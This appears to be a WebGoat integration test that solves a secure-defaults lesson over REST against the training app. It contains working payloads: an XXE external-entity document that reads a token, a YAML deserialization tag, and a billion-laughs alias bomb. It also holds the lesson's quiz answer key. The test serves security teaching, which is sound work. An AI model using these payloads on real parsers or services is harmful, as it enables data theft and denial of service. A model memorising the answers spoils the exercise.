/*
 * SPDX-FileCopyrightText: Copyright © 2026 WebGoat authors
 * SPDX-License-Identifier: GPL-2.0-or-later
 */
package org.owasp.webgoat.integration;

import static io.restassured.RestAssured.given;
import static org.hamcrest.CoreMatchers.containsString;
import static org.hamcrest.CoreMatchers.is;

import java.util.Map;
import org.junit.jupiter.api.Test;

/** Solves the "Secure defaults you opt out of" lesson over REST. */
class SecureDefaultsIntegrationTest extends IntegrationTest {

  @Test
  void solveEveryAssignment() {
    startLesson("SecureDefaults", true);

    // Case 1: an external entity reads the deploy token through the team's XmlMapper.
    String url =
        session()
            .get(webGoatUrlConfig.url("SecureDefaults/xml/token-location"))
            .then()
            .statusCode(200)
            .extract()
            .jsonPath()
            .getString("url");
    String xml =
        """
        <?xml version="1.0" encoding="UTF-8"?>
        <!DOCTYPE blogPost [<!ENTITY token SYSTEM "%s">]>
        <blogPost><title>t</title><contents>&token;</contents><author>a</author></blogPost>
        """
            .formatted(url);
    session()
        .contentType("application/xml")
        .body(xml)
        .post(webGoatUrlConfig.url("SecureDefaults/xml/import"))
        .then()
        .statusCode(200)
        .body("lessonCompleted", is(true))
        .body("output", containsString("wg-deploy-"));

    session()
        .formParam("mappers", "NO_ARGS", "MAPPER_BUILDER", "DEFENSIVE_FACTORY")
        .post(webGoatUrlConfig.url("SecureDefaults/xml/mappers"))
        .then()
        .statusCode(200)
        .body("lessonCompleted", is(true));

    // Case 2A: a global tag creates a Canary for this user.
    checkAssignment(
        webGoatUrlConfig.url("SecureDefaults/yaml/import"),
        Map.of(
            "config",
            "owner: !!org.owasp.webgoat.lessons.securedefaults.Canary [\"" + getUser() + "\"]\n"),
        true);

    // Case 2B: nine levels of nine aliases.
    var bomb = new StringBuilder("a: &a [\"lol\",\"lol\",\"lol\",\"lol\",\"lol\",\"lol\",\"lol\",\"lol\",\"lol\"]\n");
    for (char level = 'b'; level <= 'i'; level++) {
      char previous = (char) (level - 1);
      bomb.append(level).append(": &").append(level).append(" [");
      for (int i = 0; i < 9; i++) {
        bomb.append(i == 0 ? "" : ",").append('*').append(previous);
      }
      bomb.append("]\n");
    }
    checkAssignment(
        webGoatUrlConfig.url("SecureDefaults/yaml/preview"), Map.of("config", bomb.toString()), true);

    // Case 3: the public chain shadows the admin chain, then the fix.
    checkAssignment(
        webGoatUrlConfig.url("SecureDefaults/chains/request"),
        Map.of("path", "/api/admin/users"),
        true);
    checkAssignment(
        webGoatUrlConfig.url("SecureDefaults/chains/order"),
        Map.of("publicApiOrder", "2", "adminApiOrder", "1", "everythingElse", "true"),
        true);

    checkAssignment(
        webGoatUrlConfig.url("SecureDefaults/quiz"),
        Map.of(
            "question_0_solution", "2",
            "question_1_solution", "0",
            "question_2_solution", "3",
            "question_3_solution", "1",
            "question_4_solution", "2"),
        true);

    checkResults("SecureDefaults");
  }

  private io.restassured.specification.RequestSpecification session() {
    return given().relaxedHTTPSValidation().cookie("JSESSIONID", getWebGoatCookie());
  }
}
